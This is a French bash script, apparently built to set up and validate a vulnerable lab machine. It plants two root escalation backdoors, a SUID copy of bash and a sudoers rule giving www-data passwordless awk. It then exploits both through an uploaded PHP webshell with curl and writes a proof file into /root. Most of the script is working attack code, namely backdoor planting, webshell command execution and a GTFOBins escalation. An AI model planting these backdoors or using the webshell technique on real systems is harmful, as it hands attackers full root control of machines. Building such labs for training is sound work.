#!/bin/bash
# Faille 4 - escalade de privileges root sur debian37.
# A lancer : sudo bash privesc.sh
# Plante 2 vecteurs d'escalade puis les exploite DEPUIS le webshell (www-data) pour prouver www-data -> root.
set -e
WS="http://localhost/cinema/uploads/shell.php"

echo "=== [SETUP] Plantation des vecteurs d'escalade (faille 4) ==="
# Vecteur 1 : binaire SUID (copie de bash, theme maintenance TMS)
cp /bin/bash /usr/local/bin/tms-maint
chmod 4755 /usr/local/bin/tms-maint
echo "[OK] SUID plante : /usr/local/bin/tms-maint"
ls -l /usr/local/bin/tms-maint

# Vecteur 2 : sudo NOPASSWD mal configure pour www-data (GTFOBins awk)
echo 'www-data ALL=(ALL) NOPASSWD: /usr/bin/awk' > /etc/sudoers.d/tms-maint
chmod 440 /etc/sudoers.d/tms-maint
if visudo -c -f /etc/sudoers.d/tms-maint >/dev/null; then
  echo "[OK] sudoers.d valide : www-data -> NOPASSWD /usr/bin/awk"
else
  echo "[ERREUR] sudoers invalide, on retire"; rm -f /etc/sudoers.d/tms-maint; exit 1
fi

echo
echo "=== [ENUM] Ce que l'attaquant www-data decouvre via le webshell ==="
echo "--- binaires SUID : find / -perm -4000 ---"
curl -s -G "$WS" --data-urlencode "c=find / -perm -4000 -type f 2>/dev/null" | grep -E "tms-maint|sudo|find|awk" || true
echo "--- droits sudo de www-data : sudo -n -l ---"
curl -s -G "$WS" --data-urlencode "c=sudo -n -l 2>&1" || true

echo
echo "=== [EXPLOIT] Depuis le webshell (www-data) vers root ==="
echo "--- qui suis-je au depart ? ---"
curl -s -G "$WS" --data-urlencode "c=id"
echo "--- vecteur 1 : SUID tms-maint (-p garde l'euid root) ---"
curl -s -G "$WS" --data-urlencode "c=/usr/local/bin/tms-maint -p -c 'id'"
echo "--- vecteur 2 : sudo awk (GTFOBins) + ecriture dans /root ---"
curl -s -G "$WS" --data-urlencode "c=sudo /usr/bin/awk 'BEGIN{system(\"id; id > /root/privesc_proof.txt; echo PWNED-PAR-WWW-DATA >> /root/privesc_proof.txt\")}'"

echo "--- preuve : /root/privesc_proof.txt (repertoire root-only) ecrit par www-data ---"
cat /root/privesc_proof.txt

echo
echo "=== FIN : faille 4 (escalade root Linux) validee ==="
echo "Nettoyage eventuel : rm /usr/local/bin/tms-maint /etc/sudoers.d/tms-maint /root/privesc_proof.txt"
